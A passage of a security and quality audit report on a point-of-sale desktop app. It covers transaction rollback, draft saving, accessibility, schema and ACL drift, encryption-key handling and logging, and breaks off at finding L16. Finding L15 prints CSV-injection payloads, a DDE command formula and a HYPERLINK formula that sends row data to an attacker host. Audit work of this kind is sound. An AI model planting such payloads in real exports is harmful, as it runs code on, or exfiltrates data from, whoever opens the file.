> `Db` holds one long-lived `Mutex<Connection>` (db/mod.rs `conn: Mutex<Connection>`) reused for the life of the process. In all three wrappers — with_conn (1699), with_conn_immediate (1727) and with_tx (1767) — the COMMIT is `conn.execute("COMMIT", [])?`, so a COMMIT error propagates out of the function while the transaction is still open; nothing rolls it back. Likewise a failing ROLLBACK on the error path is only `log::error!`-ed and swallowed. Concrete trigger: a shop PC with a full disk. A sale's COMMIT returns SQLITE_FULL, the command returns an error, and the connection stays inside a write transaction holding its pending pages. Every subsequent command then fails at `BEGIN` with "cannot start a transaction within a transaction" — sales, lookups, day close, everything, since even reads go through with_conn's BEGIN. The POS is bricked until the process is killed, and on restart the pending writes are discarded. The guard is also `self.conn.lock().expect("db lock poisoned")`, so any panic inside a closure poisons the mutex and converts the same situation into a panic on every later DB call.

**Evidence**

```
        conn.execute("BEGIN", []).map_err(E::from)?;
        match f(&conn) {
            Ok(v) => {
                conn.execute("COMMIT", []).map_err(E::from)?;
                log::info!("[DB] COMMIT cid={cid} tables={tables}");
                Ok(v)
            }
            Err(e) => {
                if let Err(rb_err) = conn.execute("ROLLBACK", []) {
                    log::error!("[DB] ROLLBACK failed cid={cid}: {rb_err}");
                } else {
```

**Suggested fix**

On a COMMIT error, attempt `ROLLBACK` before returning the error (and log if that also fails); on a ROLLBACK error, mark the Db unusable rather than returning as if it succeeded. The cheap version is a helper that always runs `let _ = conn.execute("ROLLBACK", []);` on any non-Ok exit from the COMMIT.


### M67. "Save as Draft" saves nothing — it only clears the dirty flag, and unmount cancels the pending autosave

- **Where:** `src/pos/sales/SalesPage.tsx:317`
- **Dimension:** ux
- **Severity:** medium *(raised as high, corrected by impact review)*

**Failure scenario**

> Cashier scans one tin onto a fresh bill at t=0. The phone rings; at t≈1.2 s she clicks "Back to sales" and picks "Save as Draft" so she can come back to it. The 2 s debounce has not fired yet, `exit()` unmounts SalesPage, the cleanup clears the timer, and `saveDraft` is never called — no `drafts` row was ever written for this cart. She returns, opens Sales, and there is no draft badge and nothing to restore. The button she pressed said "Save as Draft" and performed no save. The partial-loss variant is worse because it is silent: on a cart she has been editing for a while, the last edit before the click (the payment split she just typed, the discount she just applied) is dropped while the rest is restored, so the restored draft looks complete but is wrong.

**Evidence**

```
  function handleSaveDraftAndExit() {
    resetDirty();
    setShowExitModal(false);
    if (pendingTabSwitch) {
      draft.dropCustomLines();
      setKind(pendingTabSwitch);
      setPendingTabSwitch(null);
      return;
    }
    const exit = pendingExit ?? onExit;
    setPendingExit(null);
    exit();
  }

```

**Suggested fix**

Have `useAutosave` expose a `flush()` that clears the timer and awaits `saveDraft(formType, JSON.stringify(dataRef.current))`, and make all three `handleSaveDraftAndExit` handlers `await flush()` before navigating. Disable the modal's buttons while the flush is in flight so the cashier cannot leave mid-write.


### M68. Picking "Save as Draft" on the FBill→Bill tab switch silently deletes the custom lines it promised to save

- **Where:** `src/pos/sales/SalesPage.tsx:320`
- **Dimension:** ux
- **Severity:** medium *(raised as high, corrected by impact review)*

**Failure scenario**

> Cashier is on the FBill tab with three catalogued items and two hand-typed custom lines ("labour ₹300", "tinting ₹150"). She realises it should be a regular Bill and clicks the Bill tab. The modal says her custom items can't transfer and offers Save as Draft / Discard. She picks "Save as Draft" — the option whose whole point is not losing them. `dropCustomLines()` deletes both custom lines from state immediately, and because `handleSaveDraftAndExit` performs no write and the component does not unmount on a tab switch, the next autosave tick persists the cart *without* them. The ₹450 of labour and tinting is gone from both the screen and the draft, with no toast and no undo; the bill total silently drops by ₹450 and she has no indication anything was removed.

**Evidence**

```
  function handleSaveDraftAndExit() {
    resetDirty();
    setShowExitModal(false);
    if (pendingTabSwitch) {
      draft.dropCustomLines();
      setKind(pendingTabSwitch);

// dropCustomLines removes exactly the lines the modal is warning about
// (useSaleDraft.ts:324-326):
  const dropCustomLines = useCallback(() => {
    setLines((prev) => prev.filter((l) => l.item_id !== null || l.formula_id !== null));
  }, []);

// and the copy the cashier reads offers "save" as the alternative to losing them
```

**Suggested fix**

On the `pendingTabSwitch` branch, persist the full cart (including the custom lines) under a dedicated draft key before calling `dropCustomLines()`, and surface what happened — e.g. `toast.info("2 custom lines saved to the FBill draft and removed from this bill")`. If keeping them is not feasible, relabel that button for this branch so it does not read "Save as Draft" while discarding, and list the affected line names in the modal description.


### M69. A failed day close leaves the confirm dialog open with the error rendered behind its backdrop

- **Where:** `src/pos/dayClose/DayClosePage.tsx:306`
- **Dimension:** ux
- **Severity:** medium *(raised as high, corrected by impact review)*

**Failure scenario**

> Owner counts the drawer at 9pm, clicks "Close day", reviews the summary and clicks "Confirm close". The backend rejects it (date already closed by the other cashier's shift row, a backup-gate refusal, or a permission error). `setSubmitting(false)` runs, the button stops spinning, the dialog stays open, and the only change on screen is a red strip that renders behind the modal's dimmed backdrop and outside the dialog's inert boundary — it cannot be focused, scrolled to, or read by the keyboard user, and on a full-height form it is below the fold entirely. From the owner's seat, Confirm did nothing. She clicks Confirm again, and again. Nothing tells her why the shop's day will not close.

**Evidence**

```
    } catch (e) {
      setFormError(`Close failed: ${extractError(e)}`);
    } finally {
      setSubmitting(false);
    }
  }

// `confirming` is only cleared by resetFormState() (DayClosePage.tsx:324),
// which runs on the SUCCESS path (line 305) — never in the catch. So the native
// <dialog> stays in the top layer while the message renders underneath it,
// inside Card 3 of the form (DayClosePage.tsx:538-542):
          {formError && (
            <div className="mt-3 rounded-lg bg-destructive/10 px-4 py-2 text-sm text-destructive" role="alert" aria-live="assertive">
              {formError}
```

**Suggested fix**

In the catch, either `setConfirming(false)` so the message the page already renders becomes visible, or — better — render `formError` inside the InlineDialog body, above the action row, so the failure appears exactly where the click happened. Also disable the Confirm button when `alreadyClosed` is true, matching the outer "Close day" button at line 546, so the guard at line 285 (`if (submitting || alreadyClosed) return;`) never becomes a silent no-op.


---

## Low (46)

### L1. Sortable column headers in DataList are click-only divs — no list in the app can be sorted by keyboard

- **Where:** `src/components/ui/DataList.tsx:487`
- **Dimension:** a11y
- **Severity:** low *(raised as high, corrected by impact review)*

**Failure scenario**

> A stocker who works keyboard-only (or any AT user) opens Items (#/items). ItemList marks 5 columns `sortable: true` (src/domain/items/ItemList.tsx:341,357,384,396,414) including Stock and Price. The header element has no `tabIndex`, no `role="button"`, and no `onKeyDown` — so Tab never lands on it and neither Enter nor Space can fire the `onClick`. The user cannot sort by Stock to find low-stock items; the feature is reachable by mouse only. Same on CustomerList (3 sortable cols), SalesListPage (3), InwardListPage, ReturnListPage, FormulaDetailsPage (4), CategoryAdmin, ManageTypes. Additionally `aria-sort` is never set on the columnheader and the direction is carried solely by a bare `<ChevronUp/ChevronDown>` with no accessible name, so even a mouse-using screen-reader user cannot tell which column the list is sorted on. WCAG 2.1.1 Keyboard (Level A) and 4.1.2.

**Evidence**

```
<div
  key={col.id ?? ...}
  role="columnheader"
  style={cellStyle(col)}
  className={cn(
    "flex items-center px-3 py-2 font-medium transition-colors duration-fast motion-reduce:transition-none",
    alignClass(col.align),
    col.sortable && col.sortField && "cursor-pointer select-none hover:text-foreground hover:bg-muted/50",
    col.className,
  )}
  onClick={
    col.sortable && col.sortField
      ? () => { if (sortField !== col.sortField) { setSort(col.sortField!, "asc"); } ... }
      : undefined
```

**Suggested fix**

Render the sortable header's inner content as a real `<button type="button">` carrying the onClick, and put `aria-sort={sortField === col.sortField ? (sortDir === "asc" ? "ascending" : "descending") : "none"}` on the `role="columnheader"` div. Mark the chevrons `aria-hidden`.


### L2. DataList arrow-key row cursor is visual-only and desyncs from DOM focus, so Enter opens a different row than the screen reader announced

- **Where:** `src/components/ui/DataList.tsx:344`
- **Dimension:** a11y
- **Severity:** low *(raised as high, corrected by impact review)*

**Failure scenario**

> `setFocusedIndex` only repaints a ring (`isFocused && "bg-muted/60 ring-1 ring-ring"`, line 597) — it never calls `.focus()` on the row and the `role="grid"` container carries no `aria-activedescendant`. Rows themselves are focusable (`tabIndex={onRowClick ? 0 : -1}`, line 582) and `onFocus` seeds `focusedIndex` (line 586). Concrete: on Sales (#/sales/list) a cashier Tabs into the grid and lands on row 0 — NVDA announces the first sale. They press ArrowDown twice; `focusedIndex` becomes 2 but DOM focus is still row 0, so NVDA still says the first sale. They press Enter and `onRowClick(rows[2])` fires — the app opens the third sale's detail page while the screen reader had been reading the first. WCAG 2.4.3 / 4.1.2.

**Evidence**

```
if (e.key === "ArrowDown") {
  e.preventDefault();
  setFocusedIndex((cur) => { ... return dataRowIndices[Math.min(dataRowIndices.length - 1, pos + 1)] ?? cur; });
} else if (e.key === "ArrowUp") { ... }
else if (e.key === "Enter" && focusedIndex !== null && onRowClick) {
  const row = rows[focusedIndex];
  if (row) { e.preventDefault(); onRowClick(row, focusedIndex); }
}
```

**Suggested fix**

In the ArrowUp/ArrowDown branches, after setting the index, move real focus: `scrollerRef.current?.querySelector<HTMLElement>(`[data-row-index="${next}"]`)?.focus()`. The existing `onFocus` handler then keeps `focusedIndex` in sync and Enter always targets the announced row.


### L3. Radio renders a visually-hidden native input with zero focus styling — keyboard focus is completely invisible

- **Where:** `src/components/ui/Radio.tsx:14`
- **Dimension:** a11y
- **Severity:** low *(raised as high, corrected by impact review)*

**Failure scenario**

> The real `<input>` is `sr-only`, so the browser's own focus ring is drawn on a 1px clipped box and is invisible. The substitute visual (the `<span>` circle) has no `peer-focus-visible:` style, and the `<input>` is not given the `peer` class, so no focus style can reach it. In Settings > Hardware (src/shell/routes/settings/HardwareSettings.tsx:398) an owner Tabs through the printer-selection radios: focus moves, arrow keys change the selection, but nothing on screen changes except the filled dot — there is no indication of which option currently has focus. WCAG 2.4.7 Focus Visible (Level AA). The codebase already knows the correct pattern — src/lib/security/lockScreen.tsx:224-226 uses `className="peer sr-only"` plus `peer-checked:border-primary peer-focus-visible:ring-2 peer-focus-visible:ring-ring/40` — so Radio.tsx is drift from an established in-repo fix.

**Evidence**

```
      <span
        className={cn(
          "flex h-4 w-4 items-center justify-center rounded-full border-2 transition-colors",
          checked
            ? "border-primary bg-primary"
            : "border-muted-foreground/40 bg-background hover:border-muted-foreground/60",
        )}
      >
        {checked && <span className="h-1.5 w-1.5 rounded-full bg-primary-foreground" />}
      </span>
      <input
        type="radio"
        name={name}
        checked={checked}
```

**Suggested fix**

Add `peer` to the input's className and `peer-focus-visible:ring-2 peer-focus-visible:ring-ring/40` to the circle span, mirroring lockScreen.tsx:226.


### L4. Account menu and Download menu strip the focus outline and replace it with a 1.10:1 background change

- **Where:** `src/shell/AppShell.tsx:748`
- **Dimension:** a11y
- **Severity:** low *(raised as high, corrected by impact review)*

**Failure scenario**

> `focus:outline-none` removes the UA focus ring and the only replacement is a background swap. Computed from the actual tokens: `--muted: 210 40% 96.1%` = #F1F5F9 against `--popover: 0 0% 100%` = #FFFFFF gives 1.10:1; the Logout item's `bg-destructive/10` over white is 1.14:1. Both are below the 3:1 that any focus indicator needs to be perceivable, and in practice indistinguishable on a counter monitor. Concrete: a keyboard user opens the sidebar account menu and Tabs — Lock, Switch User, Logout all look identical while focused, so they cannot tell whether Enter will lock the till or log the shift out. The identical pattern is in src/components/ui/DownloadMenu.tsx:153 (`focus:bg-muted focus:outline-none`) for the CSV/XLSX/PDF items. WCAG 2.4.7.

**Evidence**

```
className="flex w-full items-center gap-2.5 rounded-lg px-3 py-2 text-left text-foreground transition-colors hover:bg-muted focus:bg-muted focus:outline-none"
... (Switch User, line 758, same)
className="flex w-full items-center gap-2.5 rounded-lg px-3 py-2 text-left text-destructive transition-colors hover:bg-destructive/10 focus:bg-destructive/10 focus:outline-none"
```

**Suggested fix**

Replace `focus:outline-none` with the ring pattern already used elsewhere in AppShell: `outline-none focus-visible:ring-2 focus-visible:ring-ring/40` (as on SidebarLinkButton, AppShell.tsx:556).


### L5. Converting a quotation to a final bill moves stock in the DB but invalidates only the dashboard cache, so the Items page and stock-health strip keep serving pre-sale quantities

- **Where:** `src/pos/sales/SalesPage.tsx:298`
- **Dimension:** arch
- **Severity:** low *(raised as high, corrected by impact review)*
- **Corroborated:** DUP-QUOT — stock + txn + ux + state + arch all landed on convert_quotation

**Failure scenario**

> `src-tauri/src/commands/sales/quotation.rs:104-106` documents convert_quotation as "Creates new INV-no, inserts stock movements". Cashier opens Items (ItemList.tsx:116 caches endpoint `cmd_list_items_paged`; :104 caches `["list-metrics","stock_health_summary"]`), switches to Sales, converts a quotation for 10 L of a paint, switches back to Items. `invalidateStockViews` (lib/query/invalidateList.ts:16-21) is the only thing that busts those two keys and it is never called here — only `["dashboard"]` is. The Items grid and the stock-health strip still show the pre-conversion qty until an unrelated refetch. A cashier reading that figure oversells stock that is already committed. The ESLint rule written precisely to stop this (.eslintrc.cjs `no-restricted-syntax` on `invalidateQueries`) fires here, but `.github/workflows/ci.yml:38-39` runs `pnpm lint` with `continue-on-error: true`, so the guard has never blocked a merge.

**Evidence**

```
      .then((newId) => {
        toast.success(`Quotation ${sale.no} → Bill #${newId}`);
        void refreshRecent();
        void queryClient.invalidateQueries({ queryKey: ["dashboard"] });
      })

// vs. the correct sibling path in the SAME file, line 211:
          void invalidateStockViews(queryClient);
          void invalidateList(queryClient, "cmd_list_sales_paged");
```

**Suggested fix**

Replace line 298 with `void invalidateStockViews(queryClient); void invalidateList(queryClient, "cmd_list_sales_paged");` (matching line 211-212), then drop `continue-on-error: true` from ci.yml:39 once the remaining 6 raw call sites are converted.


### L6. The xtask SQL drift detector validates Rust queries against schema.sql, which the app never executes — the live schema is schema_final.sql and the two disagree on nearly every sales column

- **Where:** `xtask/src/main.rs:26`
- **Dimension:** arch
- **Severity:** low *(raised as high, corrected by impact review)*

**Failure scenario**

> `sales` in schema.sql has columns `sale_number, kind, subtotal_paise, total_paise, paid_paise, balance_paise`; in schema_final.sql it has `no, date, subtotal, bill_discount, total, paid_amount, payment_modes_json`. Two distinct consequences, both live. (1) False negatives: `tables.contains_key(&table_name)` silently drops any table absent from schema.sql, and schema.sql has no `formulas`, `drafts`, `printers`, `printer_mappings`, `sale_units`, `purchase_units`, `item_purchase_packaging`, or `daily_counters` — so every query in the 1278-line `commands/formulas.rs`, plus all printer and unit queries, gets zero column checking. (2) False positives: `reports.rs:300` runs `SELECT SUM(s.total - s.paid_amount) FROM sales s`; `sales` IS in schema.sql's map, `paid_amount` is not one of its columns, so the checker reports drift on correct code. Either way `cargo run -p xtask -- check --sql` cannot be trusted, and nothing runs it: the module header (line 15) says "Wired into CI via .github/workflows/drift.yml", that file does not exist, and ci.yml contains no xtask invocation at all.

**Evidence**

```
const SCHEMA_PATH: &str = "src-tauri/src/db/schema.sql";

// but src-tauri/src/db/mod.rs:10 is what actually runs:
pub(crate) const SCHEMA_FINAL: &str = include_str!("schema_final.sql");

// and xtask/src/main.rs, check_sql_drift():
                    if !table_name.is_empty() && tables.contains_key(&table_name) {
                        referenced_tables.push(table_name);
                    }
```

**Suggested fix**

Point `SCHEMA_PATH` at `src-tauri/src/db/schema_final.sql`, make unknown tables a hard failure instead of a silent skip, and add the `cargo run -p xtask -- check` step to ci.yml (or delete xtask, which is the honest option if nobody will own it).


### L7. Two schema files each declare themselves "the single source of truth"; the one the app never reads is the one whose header instructs you to edit it, and db/mod.rs misdescribes the relationship

- **Where:** `src-tauri/src/db/schema.sql:3`
- **Dimension:** arch
- **Severity:** low *(raised as high, corrected by impact review)*

**Failure scenario**

> A new engineer follows schema.sql's own instruction and adds a column there (it is the file named `schema.sql`, it is 811 lines of plausible DDL, and its header says fresh installs run it). `Db::open` (mod.rs:70) only ever executes `SCHEMA_FINAL`, so the column never exists in any database and the first query against it fails at runtime with `no such column`. The mod.rs comment claiming schema_final "absorbs" schema.sql is demonstrably false — schema_final *renames* schema.sql's columns (`sale_number`→`no`, `total_paise`→`total`, `paid_paise`→`paid_amount`) and changes the status CHECK from `('open','finalized','voided','converted')` to `('quotation','final','fbill')`, so it is a different generation of the schema, not a superset. Three further dead files compound it: `schema_v1.sql`, `schema_v2.sql`, `schema_v4.sql` are all git-tracked and referenced by nothing but comments.

**Evidence**

```
-- This file is the single source of truth for the production DB. Every
-- fresh install runs this once during first launch. Any future change
-- goes into src-tauri/src/db/migrations/NNN__slug.sql

// schema_final.sql:4 says the same thing about itself:
-- THIS IS the single source of truth for a fresh database.  Every table,

// db/mod.rs:7-9:
/// Canonical final schema for a fresh database — absorbs every table, index,
/// and seed row from schema.sql plus migrations 001–009 so that a new DB
/// needs zero migrations.
```

**Suggested fix**

Delete schema.sql and schema_v{1,2,4}.sql (they are in git history and `docs/schema-archive/legacy/` already holds the migration chain), or move them under `docs/schema-archive/` and strip the "single source of truth" header. Correct the mod.rs:7-9 doc comment to say schema_final replaced schema.sql rather than absorbed it.


### L8. The ACL has three claimed sources of truth; build.rs generates a TypeScript ACL that nothing imports, while the UI reads a hand-maintained mirror that has already drifted by one command

- **Where:** `src/lib/security/acl.ts:2`
- **Dimension:** arch
- **Severity:** low *(raised as medium, corrected by impact review)*
- **Corroborated:** DUP-ACL — rbac + arch found the same ACL triplication

**Failure scenario**

> `src-tauri/build.rs:67-68` writes `src/lib/security/acl.generated.ts` from `/commands.toml` (the project's declared ACL single source of truth) and it is git-tracked — but nothing in `src/` imports it; the Rust half of the same codegen (`acl_generated.rs`) *is* consumed, at ipc_auth.rs:1353/1383/1392. The UI instead imports `canDo` from the hand-written `acl.ts` (src/domain/items/ItemList.tsx:65, src/domain/vendors/VendorList.tsx:20), whose header names a third source of truth, ipc_auth.rs. Diffing the two maps, `cmd_count_active_cashiers: "cashier"` is present in acl.generated.ts:140 and absent from acl.ts. Because `OPS[op]` is then `undefined`, `RANK[undefined]` is `undefined`, and `RANK[role] >= undefined` evaluates false for every role including owner, any UI affordance gated on `canDo(role, "cmd_count_active_cashiers")` is hidden from the owner — silently, since the default-deny is exactly what an unknown key looks like. The command is live today (src/pos/api.ts:90 invokes it directly, bypassing canDo), so the breakage is one `canDo` call away rather than currently firing — but the build-time guard that exists to prevent it is wired to a file no frontend code reads.

**Evidence**

```
/**
 * Mirror of src-tauri/src/security/ipc_auth.rs. Update both in lockstep when ACL changes.
...
 * Source of truth: `COMMAND_ACL` in `ipc_auth.rs` (lines 75–933).

// acl.ts:321-326 — the function the UI actually calls:
export function canDo(
  role: Role | null | undefined,
  op: string,
): boolean {
  return role != null && RANK[role] >= RANK[OPS[op]];
}
```

**Suggested fix**

Make `acl.ts` re-export `ACL`/`canInvoke` from `acl.generated.ts` and keep only the handful of documented frontend-only keys (`archive_item`, `create_vendor_payment`, `import_items`) as a local overlay, so build.rs regeneration is the only way the command map changes.


### L9. The SQLCipher DEK is copied into two unzeroized heap Strings on every unlock

- **Where:** `src-tauri/src/db/mod.rs:55`
- **Dimension:** crypto
- **Severity:** low *(raised as high, corrected by impact review)*

**Failure scenario**

> `hex::encode` allocates a 64-char String holding the full DEK, and `format!` allocates a second String containing the same hex inside the PRAGMA text. Both are dropped without zeroization, leaving two copies of the master key in freed heap that persist until the allocator reuses those pages — and from there into a swap file, a hibernation image, or a process dump. This runs on every `unlock`, every `restore_from_recovery`, and every decoy open (`db/mod.rs:1655` repeats it for `open_in_memory`). The struct field itself is carefully `Zeroizing<[u8; 32]>` with a manual `Drop` (mod.rs:1801-1805), and `commands/backup.rs:235` deliberately wraps its own `dek_hex` in `Zeroizing`, so the intent is clearly to keep the key off the heap — this path defeats it. Recovering that 64-hex string gives an attacker the DB directly, with no PIN, no Argon2id, and no lockout: the whole key hierarchy is bypassed, which matters for a product that ships `anti_dump` and `anti_forensic` on the premise that RAM/disk residue is in scope.

**Evidence**

```
    pub fn open(path: &Path, dek: &[u8; 32]) -> Result<Self, rusqlite::Error> {
        let conn = Connection::open(path)?;

        // -- Key material --------------------------------------------------
        let key_hex = hex::encode(dek);
        conn.execute_batch(&format!("PRAGMA key = \"x'{key_hex}'\";"))?;
```

**Suggested fix**

Build the PRAGMA into a `Zeroizing<String>` (`let mut stmt = Zeroizing::new(format!(...))` over a `Zeroizing<String>` hex) and let it scrub on drop, matching what `commands/backup.rs:235` already does. Apply to both `Db::open` and `Db::open_in_memory`.


### L10. The decoy keywrap row's recovery wrapper is keyed with the empty passphrase, so anyone reading the sidecar can identify and open the decoy without a credential

- **Where:** `src-tauri/src/security/pde.rs:124`
- **Dimension:** crypto
- **Severity:** low *(raised as medium, corrected by impact review)*

**Failure scenario**

> `provision_decoy_db_impl` (and `migrate_single_to_pde` at pde.rs:187, identically) wraps the decoy DEK under `Argon2id("", rec_salt)` — a key with zero secret input. An examiner who has the sidecar plaintext (trivially obtainable on macOS via finding 1, or from a temp-dir leftover via finding 6) runs one Argon2id derivation with the empty string against each row's `rec_wrapped_dek`; the AES-GCM tag verifies on exactly the rows whose DEK is the decoy, and fails on the owner's real row where the wrapper is keyed by the real 12+ char passphrase. That is a cryptographic proof that the install carries a planted decoy, and it also hands over `dek_decoy`, letting the examiner open the fake shop DB without ever learning the decoy PIN. The team already documented the deniability ceiling they accept in `db/keywrap.rs:64-72` (plaintext `role` column, row count), but this goes past it: it is a positive, key-verified distinguisher rather than an inference from layout, and it is avoidable.

**Evidence**

```
        let mut rec_kek = kdf::derive_pin_kek("", &rec_salt, &KdfParams::RECOVERY)
            .map_err(|e| AppError::Crypto(e.to_string()))?;
        let rec_wrapped_dek =
            wrap_dek(&dek_decoy, &rec_kek).map_err(|e| AppError::Crypto(e.to_string()))?;
        kdf::zeroize_key(&mut rec_kek);
```

**Suggested fix**

Give the decoy row a real recovery wrapper — wrap `dek_decoy` under a fresh random 32-byte secret that is then discarded, or under the decoy PIN — so the row is indistinguishable from a real one without the corresponding secret. Nothing reads the decoy's `rec_wrapped_dek` (`restore_from_recovery` reads `WHERE id = 1` only), so an unopenable wrapper costs nothing.


### L11. The previous session's log is secure-deleted on every app start, so no log survives a restart

- **Where:** `src-tauri/src/lib.rs:131`
- **Dimension:** errors
- **Severity:** low *(raised as high, corrected by impact review)*

**Failure scenario**

> The app crashes or hangs while a bill is being saved. The shop owner does what every user does — closes it and reopens it — and only then calls support. `run()` reaches line 132 before the log plugin is even installed and overwrites the previous log with `SECURE_DELETE_PASSES` of pattern bytes, then unlinks it (anti_forensic.rs:18-40). The crash evidence, including the `PANIC: kind=panic thread=... message=...` line the panic hook at lib.rs:224 wrote, is destroyed by the act of reopening the app. Combined with finding #2 (40 KB cap, KeepOne) there is no generation file either, so the total retained history is "whatever this process has logged since the last 40 KB rollover". Asking the owner to "reproduce it and send me the log" is the only workflow that can ever produce evidence, and any diagnosis of an intermittent fault is impossible.

**Evidence**

```
    let log_name = security::app_paths::log_name().to_string();
    let log_file = log_dir.join(&log_name);
    // Secure-delete the previous session log before starting a new one.
    let _ = security::anti_forensic::secure_delete(&log_file);
```

**Suggested fix**

Rotate instead of destroying: rename the existing log to `<name>.1` (shifting existing generations) at startup rather than `secure_delete`, and secure-delete only the generation that falls off the end. The scrub-on-wipe requirement is already served by `SecureLog::scrub` and `anti_forensic`, which run on the duress/wipe paths, not on every launch.


### L12. printSaleReceipt resolves with a success-shaped result when printing fails completely, so a failed receipt print shows no toast and writes no log

- **Where:** `src/pos/sales/printReceipt.ts:137`
- **Dimension:** errors
- **Severity:** low *(raised as high, corrected by impact review)*

**Failure scenario**

> A Windows shop with an A4 laser receipt printer (not thermal, so `isThermalPaper` is false and the ESC/POS branch at line 127 is skipped). The cashier finalizes a bill and clicks "Save and print". `printReceiptPdf` throws — the print window is blocked, or no print target is resolvable. The `catch` at line 150 runs, `isWindows()` is true so the dev-PDF fallback is skipped entirely, and `devPdfPath` stays `undefined`. Line 173 then *resolves* with `{ destination: "pdf", devPdfPath: undefined }`. In `tryPrintReceipt`, the first branch is false (no path), the second is false (not thermal), and the `catch` at line 280 never fires because nothing rejected. Result: zero toasts, zero log lines, nothing on screen. The cashier believes the receipt printed and hands the customer nothing. The identical hole exists on the standalone Print button at src/pos/sales/SaleDetailPage.tsx:83-88. Over the phone there is no way to distinguish "printer is broken" from "nobody pressed print" — no artifact of the failure exists anywhere.

**Evidence**

```
  let devPdfPath: string | undefined;
  try {
    await printReceiptPdf({ ... });
  } catch {
    // ponytail: browser print failed (e.g. popup blocked) — fall back to dev PDF on non-Windows
    if (!isWindows()) {
      try {
        ...
        devPdfPath = await ipc.printReceiptDev(sale.id, base64);
      } catch {
        devPdfPath = undefined;
      }
    }
  }
```

**Suggested fix**

Make the total-failure case explicit: after the fallback, `if (!devPdfPath) throw` (or return `{ destination: "failed", error }`) so the caller's existing `catch` fires the `Receipt not printed:` warning toast. Both swallowing `catch {}` blocks should also `logFrontend("warn", ...)` the underlying error so it lands in the session log.


### L13. Error toasts self-dismiss after 4 seconds and the only in-app log viewer is owner-gated, so a cashier who hits an error can retain nothing

- **Where:** `src/lib/feedback/toast.ts:52`
- **Dimension:** errors
- **Severity:** low *(raised as medium, corrected by impact review)*

**Failure scenario**

> Every variant, `error` included, gets the same unconditional 4,000 ms timer; there is no pause-on-hover, no sticky-on-error, and no history view. A cashier finalizing a bill hits an `AppError::Db` — `user_message()` collapses it to the literal string "Something went wrong." (src-tauri/src/error.rs:140-146) — which appears bottom-right and vanishes four seconds later, typically while the cashier is still looking at the customer. The one screen that could recover the underlying text, `cmd_read_session_logs`, is ACL'd to `owner`, and the shop's cashiers and stockers are not owners. When the cashier phones support, the only reportable fact is "it said something went wrong". Nothing on the machine that the cashier can reach retains the `code`, the correlation id, or the time. The generic collapse is a deliberate no-leak choice and is fine on its own, but it leaves the toast as the sole user-visible signal — and that signal is gone in four seconds.

**Evidence**

```
function addToast(variant: ToastVariant, message: string, href?: string) {
  const id = crypto.randomUUID();
  const next = [...toasts, { id, variant, message, href, exiting: false }];
  if (next.length > MAX_TOASTS) next.splice(0, next.length - MAX_TOASTS);
  toasts = next;
  emit();
  setTimeout(() => {
    removeToast(id);
  }, 4000);
}

// src-tauri/src/security/acl_generated.rs:203:
    ("cmd_read_session_logs", "owner"),
```

**Suggested fix**

Give `error` toasts no auto-dismiss timer (require the existing Dismiss button), and append the last ~50 toasts to an in-memory ring the cashier can open from a "Recent messages" item, with the AppError `code` shown alongside the friendly text so a support call can start from a code rather than "something went wrong".


### L14. scrub_now/on_lock_scrub_and_rotate have zero call sites, so the documented "scrub sensitive session data on lock" never runs

- **Where:** `src-tauri/src/session.rs:113`
- **Dimension:** errors
- **Severity:** low *(raised as medium, corrected by impact review)*

**Failure scenario**

> `grep -rn "on_lock_scrub_and_rotate|scrub_now" src-tauri/src` finds only these definitions — no caller anywhere. The only thing that reaches into this module from outside is `src-tauri/src/security/anti_forensic.rs:352`, `crate::session::rotate_log().ok();`, which calls rotate alone, and rotate itself is a no-op because `meta.len() < MAX_LOG_SIZE_BYTES` (10 MB) is always true given the 40 KB plugin cap from finding #2. So both halves of the lock-time handling are unreachable: the log is never zeroed on lock, and it is never rotated by this code path. The doc comment states a security property ("Called on lock to scrub sensitive session data") that no execution path delivers — a reviewer reading session.rs will conclude lock-time scrubbing is covered when it is not. This also means the `.ok()` at anti_forensic.rs:352 silently discards a real rotation failure on the wipe path, where a stale unrotated log is exactly what must not survive.

**Evidence**

```
/// Zero the current log file contents. Called on lock to scrub sensitive
/// session data before rotation.
pub fn scrub_now() -> std::io::Result<()> {
...
/// Combined lock-event handler: scrub + rotate.
pub fn on_lock_scrub_and_rotate() {
    if let Err(e) = scrub_now() {
        log::warn!("scrub_now failed: {e}");
    }
    if let Err(e) = rotate_log() {
        log::warn!("rotate_log failed: {e}");
    }
}
```

**Suggested fix**

Wire `on_lock_scrub_and_rotate()` into the lock command and the idle-auto-lock path, or delete `scrub_now`/`on_lock_scrub_and_rotate` and the comment claiming they run. Replace `rotate_log().ok()` at anti_forensic.rs:352 with a logged error — a failure there leaves unscrubbed data behind.


### L15. CSV export does not neutralize formula-leading cells — an item name is executed as a formula when the export is opened in Excel

- **Where:** `src/lib/spreadsheet.ts:41`
- **Dimension:** import
- **Severity:** low *(raised as high, corrected by impact review)*

**Failure scenario**

> The escape handles RFC-4180 quoting only; it never guards the leading `=`, `+`, `-`, `@`, TAB or CR that Excel and LibreOffice treat as the start of a formula. downloadSpreadsheet (spreadsheet.ts:118-141) feeds toCsvText straight into a .csv Blob, and DownloadMenu (src/components/ui/DownloadMenu.tsx:92-94) is the only export path for the items list and the sales reports. loadExportRows in src/domain/items/ItemList.tsx:304-324 writes `item.name`, `item.category`, `item.barcode` and the resolved location names verbatim into the row. Those fields are free text: a cashier (or an earlier CSV import, which applies no charset restriction to `name`) can create an item named `=cmd|'/c calc.exe'!A1`. The owner exports items to CSV to send to the accountant, the accountant opens it in Excel, clicks through the DDE prompt, and arbitrary code runs on the accountant's machine. `=HYPERLINK("http://attacker/"&A2,"Click")` in the same cell exfiltrates neighbouring row data with a single click and no prompt at all. Note the .xlsx branch (spreadsheet.ts:130) is not affected — aoa_to_sheet types the string values as `s` cells — so only the CSV export is exposed.

**Evidence**

```
export function toCsvText(headers: string[], rows: string[][]): string {
  const escape = (s: string) => {
    if (s.includes(",") || s.includes('"') || s.includes("\n")) {
      return `"${s.replace(/"/g, '""')}"`;
    }
    return s;
  };
```

**Suggested fix**

In `escape`, prefix any value whose first character is one of `=+-@\t\r` with a single quote (or a leading tab) before the quoting step, so it lands in the sheet as literal text.


### L16. Three updater commands authorize under alias names, leaving their real ACL entries dead — tightening commands.toml for them silently changes nothing and the drift test still passes

- **Where:** `src-tauri/src/commands/updater.rs:224`
- **Dimension:** ipc
- **Severity:** low *(raised as high, corrected by impact review)*

**Failure scenario**

